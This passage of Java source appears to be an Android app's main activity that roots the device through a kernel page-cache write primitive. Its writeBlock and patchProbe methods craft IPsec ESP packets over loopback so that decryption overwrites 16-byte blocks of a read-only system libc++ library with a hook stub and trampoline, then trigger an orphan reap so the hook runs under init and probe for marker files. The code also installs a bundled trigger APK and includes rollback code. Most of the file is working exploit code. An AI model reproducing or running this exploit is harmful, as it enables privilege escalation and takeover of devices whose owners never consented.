                hintView.setText(ready ? "临时会话已连接" : "可浏览应用和设备信息");
            }
            statusView.setTextColor(0xFFEDEFF2);
            View d = findViewById(android.R.id.icon1);
            if (d != null && d.getBackground() instanceof android.graphics.drawable.GradientDrawable) {
                ((android.graphics.drawable.GradientDrawable) d.getBackground())
                        .setColor(ready ? 0xFF2DD4BF : 0xFF8A94A6);
            }
        }
        if (rootButton != null) {
            rootButton.setText(ready ? "\u91cd\u65b0\u83b7\u53d6" : "\u83b7\u53d6 Root");
        }
    }

    private void cleanupState() {
        if (daemonAlive()) {
            writeText(daemonCmd, "__quit\n");
            seq++;
            writeText(daemonSeq, String.valueOf(seq) + "\n");
            try {
                Thread.sleep(1200);
            } catch (InterruptedException ignored) {
            }
        }
        for (String n : new String[]{"p780_state", "p780_beat", "p780_cmd", "p780_seq", "p780_out"}) {
            new java.io.File(getFilesDir(), n).delete();
        }
        if (!daemonAlive()) {
            new java.io.File(getFilesDir(), "p780_lock").delete();
        }
    }

    private boolean libraryPatched() {
        try (java.io.RandomAccessFile raf = new java.io.RandomAccessFile(PatchData.LIB, "r")) {
            raf.seek(PatchData.SENTRY);
            byte[] entry = new byte[16];
            raf.readFully(entry);
            return !hex(entry).equals(PatchData.PROLOGUE_HEX);
        } catch (Throwable t) {
            return false;
        }
    }

    private void log(String line) {
        ui.post(() -> {
            if (isFinishing() || isDestroyed()) return;
            consoleView.append(line.endsWith("\n") ? line : line + "\n");
            if (scrollView != null) {
                scrollView.post(() -> scrollView.fullScroll(View.FOCUS_DOWN));
            }
        });
    }

    private void requestRoot() {
        if (!daemonAlive()) {
            new java.io.File(getFilesDir(), "p780_lock").delete();
        }
        rootButton.setEnabled(false);
        statusView.setText("\u6b63\u5728\u5199\u5165\u8f7d\u8377\u2026");
        new Thread(() -> {
            String report = patchProbe();
            int ok = 0, bad = 0;
            for (String line : report.split("\n")) {
                if (line.contains("block 0x") && line.contains(": OK")) ok++;
                else if (line.contains("MISMATCH") || line.contains("ABORT:")) bad++;
            }
            log("\u5199\u5165\u8f7d\u8377\uff1a" + ok + " \u5757\u6210\u529f\uff0c" + bad + " \u5757\u5f02\u5e38");
            if (bad > 0) log(report);
            if (daemonAlive()) {
                ui.post(() -> {
                    rootButton.setEnabled(true);
                    refreshStatus();
                });
                return;
            }
            ui.post(() -> {
                statusView.setText("\u9700\u8981\u4e00\u6b21\u5b89\u88c5\u786e\u8ba4");
                rootButton.setEnabled(true);
                showTriggerHint();
            });
        }).start();
    }

    private void showTriggerHint() {
        installTrigger();
    }

    private void installTrigger() {
        new Thread(() -> {
            try {
                java.io.File apk = new java.io.File(getCacheDir(), ApkProvider.NAME);
                try (java.io.InputStream in = getAssets().open("trigger.apk");
                     java.io.FileOutputStream out = new java.io.FileOutputStream(apk)) {
                    byte[] buf = new byte[8192];
                    int n;
                    while ((n = in.read(buf)) > 0) {
                        out.write(buf, 0, n);
                    }
                }
                android.net.Uri uri = android.net.Uri.parse(
                        "content://" + ApkProvider.AUTHORITY + "/" + ApkProvider.NAME);
                android.content.Intent intent = new android.content.Intent(
                        android.content.Intent.ACTION_INSTALL_PACKAGE);
                intent.setData(uri);
                intent.addFlags(android.content.Intent.FLAG_GRANT_READ_URI_PERMISSION);
                ui.post(() -> {
                    startActivity(intent);
                    log("\u5df2\u6253\u5f00\u7cfb\u7edf\u5b89\u88c5\u5668\uff0c\u8bf7\u70b9\u300c\u5b89\u88c5\u300d\u3002");
                });
            } catch (Throwable t) {
                log("\u89e6\u53d1\u5b89\u88c5\u5931\u8d25: " + t);
            }
        }).start();
    }

    private String readOnlyProbe() {
        StringBuilder report = new StringBuilder();
        report.append("P780 IPsec / UDP diagnostics 0.4.0\n");
        report.append("Android API: ").append(Build.VERSION.SDK_INT).append('\n');
        report.append("Device model: ").append(Build.MODEL).append('\n');
        report.append("Kernel version: ")
                .append(System.getProperty("os.version", "unavailable")).append('\n');
        report.append("IPsec service: ");
        try {
            report.append(getSystemService(IpSecManager.class) != null
                    ? "manager accessible" : "manager unavailable");
        } catch (Exception e) {
            report.append("lookup failed: ").append(describe(e));
        }
        report.append("\nNO resource allocation; NO traffic during this check.\n");
        report.append("Does NOT establish DirtyFrag vulnerability or root access.");
        return report.toString();
    }

    private native String runValidEspSend(
            String path, int spi, int encapPort, byte[] iv, byte[] icv, byte[] expected);

    private native String runStubSelfTest();

    private native String runSysWriteProbe(String path, int offset, int spi,
            int encapPort, int seq, byte[] iv, byte[] tail, byte[] icv);

    private native String spawnOrphan();

    /** Write one 16-byte block into a readable file's page cache; returns next seq or -1. */
    private int writeBlock(StringBuilder report, String lib, int offset, byte[] desired,
            int seq, int spi, int port, byte[] encKey, byte[] authKey) {
        String at = "0x" + Integer.toHexString(offset);
        try {
            byte[] c1 = new byte[16];
            try (java.io.RandomAccessFile raf = new java.io.RandomAccessFile(lib, "r")) {
                raf.seek(offset);
                raf.readFully(c1);
            }
            Cipher dec = Cipher.getInstance("AES/ECB/NoPadding");
            dec.init(Cipher.DECRYPT_MODE, new SecretKeySpec(encKey, "AES"));
            byte[] d1 = dec.doFinal(c1);
            byte[] iv = new byte[16];
            for (int i = 0; i < 16; i++) {
                iv[i] = (byte) (d1[i] ^ desired[i]);
            }
            byte[] p2 = new byte[16];
            p2[14] = 14;
            p2[15] = 17;
            byte[] x2 = new byte[16];
            for (int i = 0; i < 16; i++) {
                x2[i] = (byte) (p2[i] ^ c1[i]);
            }
            Cipher enc = Cipher.getInstance("AES/ECB/NoPadding");
            enc.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(encKey, "AES"));
            byte[] c2 = enc.doFinal(x2);

            byte[] header = new byte[8];
            header[0] = (byte) (spi >>> 24);
            header[1] = (byte) (spi >>> 16);
            header[2] = (byte) (spi >>> 8);
            header[3] = (byte) spi;
            header[4] = (byte) (seq >>> 24);
            header[5] = (byte) (seq >>> 16);
            header[6] = (byte) (seq >>> 8);
            header[7] = (byte) seq;

            Mac mac = Mac.getInstance("HmacSHA256");
            mac.init(new SecretKeySpec(authKey, "HmacSHA256"));
            mac.update(header);
            mac.update(iv);
            mac.update(c1);
            mac.update(c2);
            byte[] icv = Arrays.copyOf(mac.doFinal(), 16);

            report.append(runSysWriteProbe(lib, offset, spi, port, seq, iv, c2, icv));

            byte[] after = new byte[16];
            try (java.io.RandomAccessFile raf = new java.io.RandomAccessFile(lib, "r")) {
                raf.seek(offset);
                raf.readFully(after);
            }
            if (Arrays.equals(after, desired)) {
                report.append("  block ").append(at).append(": OK\n");
                return seq + 1;
            }
            report.append("  block ").append(at).append(": MISMATCH ").append(hex(after)).append('\n');
        } catch (Exception e) {
            report.append("  block ").append(at).append(" failed: ").append(describe(e)).append('\n');
        }
        return -1;
    }

    private String patchProbe() {
        StringBuilder report = new StringBuilder(readOnlyProbe());
        report.append("\n\nLIBC++ SENTRY HOOK PATCH (v0.7)\n");
        byte[] stub = PatchData.stub();
        byte[] entry = PatchData.entry();
        byte[] origStub;
        byte[] origEntry;
        try (java.io.RandomAccessFile raf =
                     new java.io.RandomAccessFile(PatchData.LIB, "r")) {
            long len = raf.length();
            report.append("target: ").append(PatchData.LIB)
                    .append(" (").append(len).append(" bytes), entry 0x")
                    .append(Integer.toHexString(PatchData.SENTRY)).append('\n');
            origEntry = new byte[16];
            raf.seek(PatchData.SENTRY);
            raf.readFully(origEntry);
            if (!hex(origEntry).equals(PatchData.PROLOGUE_HEX)) {
                return report.append("ABORT: sentry prologue differs: ")
                        .append(hex(origEntry)).append('\n').toString();
            }
            origStub = new byte[stub.length];
            raf.seek(PatchData.STUB_SITE);
            raf.readFully(origStub);
        } catch (Exception e) {
            return report.append("ABORT: cannot read library: ").append(describe(e)).toString();
        }

        try (java.io.FileOutputStream out = new java.io.FileOutputStream(
                new java.io.File(getCacheDir(), "esp_orig.bin"))) {
            out.write(origStub);
            out.write(origEntry);
            report.append("backup of original bytes saved: cache/esp_orig.bin\n");
        } catch (Exception e) {
            return report.append("ABORT: cannot save backup: ").append(describe(e)).toString();
        }

        IpSecManager manager = getSystemService(IpSecManager.class);
        if (manager == null) {
            return report.append("SKIPPED: IpSecManager unavailable\n").toString();
        }
        IpSecManager.SecurityParameterIndex spi = null;
        IpSecManager.UdpEncapsulationSocket encap = null;
        IpSecTransform transform = null;
        byte[] encKey = new byte[16];
        byte[] authKey = new byte[32];
        try {
            InetAddress loopback = InetAddress.getByAddress(TEST_LOCAL);
            SecureRandom random = new SecureRandom();
            random.nextBytes(encKey);
            random.nextBytes(authKey);
            spi = manager.allocateSecurityParameterIndex(loopback);
            encap = manager.openUdpEncapsulationSocket();
            transform = new IpSecTransform.Builder(this)
                    .setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, encKey))
                    .setAuthentication(new IpSecAlgorithm(
                            IpSecAlgorithm.AUTH_HMAC_SHA256, authKey, 128))
                    .setIpv4Encapsulation(encap, encap.getPort())
                    .buildTransportModeTransform(loopback, spi);

            int seq = 1;
            report.append("writing stub (").append(stub.length).append(" bytes) at 0x")
                    .append(Integer.toHexString(PatchData.STUB_SITE)).append('\n');
            for (int i = 0; i < stub.length && seq > 0; i += 16) {
                byte[] block = Arrays.copyOfRange(stub, i, i + 16);
                seq = writeBlock(report, PatchData.LIB, PatchData.STUB_SITE + i,
                        block, seq, spi.getSpi(), encap.getPort(), encKey, authKey);
            }
            if (seq > 0) {
                report.append("writing entry trampoline at 0x")
                        .append(Integer.toHexString(PatchData.SENTRY)).append('\n');
                seq = writeBlock(report, PatchData.LIB, PatchData.SENTRY, entry,
                        seq, spi.getSpi(), encap.getPort(), encKey, authKey);
            }
            if (seq < 0) {
                return report.append("PATCH FAILED; originals saved for rollback\n").toString();
            }
            report.append("all blocks written; triggering orphan reap\n");
            report.append(spawnOrphan());
            try {
                Thread.sleep(3000);
            } catch (InterruptedException ignored) {
                Thread.currentThread().interrupt();
            }
            String[] probes = {
                    "/dev/p780_init_marker",
                    "/dev/p780_cap_exec",
                    "/dev/p780_exec_failed",
                    "/data/local/tmp/p780_cap_data",
                    "/data/local/tmp/p780_cap_exec",
            };
            boolean anyMarker = false;
            for (String probe : probes) {
                java.io.File f = new java.io.File(probe);
                boolean exists = f.exists();
                String content = "";
                if (exists) {
                    anyMarker = true;
                    try (java.io.FileInputStream in = new java.io.FileInputStream(f)) {
                        byte[] buf = new byte[64];
                        int n = in.read(buf);
                        if (n > 0) {
                            content = new String(buf, 0, n, StandardCharsets.UTF_8).trim();
                        }
                    } catch (Exception e) {
                        content = "(unreadable: " + describe(e) + ")";
                    }
                }
                report.append("  ").append(probe).append(": ")
                        .append(exists ? "PRESENT" : "absent")
                        .append(content.isEmpty() ? "" : " -> " + content)
                        .append('\n');
            }
            report.append(anyMarker
                    ? "RESULT: init-domain actions ran; see per-path outcomes above.\n"
                    : "RESULT: no marker at all; hook may not have run.\n");
        } catch (Exception e) {
            report.append("patch failed: ").append(describe(e)).append('\n');
        } finally {
            if (transform != null) { try { transform.close(); } catch (Exception ignored) { } }
            if (encap != null) { try { encap.close(); } catch (Exception ignored) { } }
            if (spi != null) { try { spi.close(); } catch (Exception ignored) { } }
            Arrays.fill(encKey, (byte) 0);
            Arrays.fill(authKey, (byte) 0);
        }
        return report.toString();
    }

    private String unpatchProbe() {
        StringBuilder report = new StringBuilder(readOnlyProbe());
        report.append("\n\nLIBC++ HOOK ROLLBACK (v0.7)\n");
        // Split the backup by its own length so a different stub version can
        // still be rolled back (last 16 bytes are the entry trampoline).
        byte[] saved = new byte[8192];
        try (java.io.FileInputStream in = new java.io.FileInputStream(
                new java.io.File(getCacheDir(), "esp_orig.bin"))) {
            int read = 0;
            while (read < saved.length) {
                int n = in.read(saved, read, saved.length - read);
                if (n <= 0) {
                    break;
                }
                read += n;
            }
            if (read < 32) {
                return report.append("ABORT: backup incomplete\n").toString();
            }
            saved = Arrays.copyOf(saved, read);
        } catch (Exception e) {
            return report.append("ABORT: no backup: ").append(describe(e)).toString();
        }

        IpSecManager manager = getSystemService(IpSecManager.class);
        IpSecManager.SecurityParameterIndex spi = null;
        IpSecManager.UdpEncapsulationSocket encap = null;
        IpSecTransform transform = null;
        byte[] encKey = new byte[16];
        byte[] authKey = new byte[32];
        try {
            InetAddress loopback = InetAddress.getByAddress(TEST_LOCAL);
            SecureRandom random = new SecureRandom();
            random.nextBytes(encKey);
            random.nextBytes(authKey);
            spi = manager.allocateSecurityParameterIndex(loopback);
            encap = manager.openUdpEncapsulationSocket();
            transform = new IpSecTransform.Builder(this)
                    .setEncryption(new IpSecAlgorithm(IpSecAlgorithm.CRYPT_AES_CBC, encKey))
                    .setAuthentication(new IpSecAlgorithm(
                            IpSecAlgorithm.AUTH_HMAC_SHA256, authKey, 128))
                    .setIpv4Encapsulation(encap, encap.getPort())
                    .buildTransportModeTransform(loopback, spi);

            int seq = 1;
            int stubLen = saved.length - 16;
            report.append("restoring entry first (stub ").append(stubLen).append(" bytes)\n");
            seq = writeBlock(report, PatchData.LIB, PatchData.SENTRY,
                    Arrays.copyOfRange(saved, stubLen, stubLen + 16),
                    seq, spi.getSpi(), encap.getPort(), encKey, authKey);
            for (int i = 0; i < stubLen && seq > 0; i += 16) {
                seq = writeBlock(report, PatchData.LIB, PatchData.STUB_SITE + i,
                        Arrays.copyOfRange(saved, i, i + 16),
                        seq, spi.getSpi(), encap.getPort(), encKey, authKey);
            }
            report.append(seq > 0 ? "ROLLBACK COMPLETE\n" : "ROLLBACK FAILED\n");
        } catch (Exception e) {
            report.append("rollback failed: ").append(describe(e)).append('\n');
        } finally {
            if (transform != null) { try { transform.close(); } catch (Exception ignored) { } }
            if (encap != null) { try { encap.close(); } catch (Exception ignored) { } }
            if (spi != null) { try { spi.close(); } catch (Exception ignored) { } }
            Arrays.fill(encKey, (byte) 0);
            Arrays.fill(authKey, (byte) 0);
        }
        return report.toString();
    }

    private static String hex(byte[] data) {
        StringBuilder out = new StringBuilder(data.length * 2);
        for (byte b : data) {
            out.append(String.format("%02x", b));
        }
        return out.toString();
    }

    private native String runFileBackedUdpProbe(String cacheDirPath);

    private native String runEspPageCacheProbe(
            String cacheDirPath, int spi, int encapPort);

    private native String runEspSendfileProbe(
            String cacheDirPath, int spi, int encapPort);

    private static String describe(Exception e) {
        String message = e.getMessage();
        return e.getClass().getSimpleName()
                + (message == null ? "" : ": " + message);
    }
}

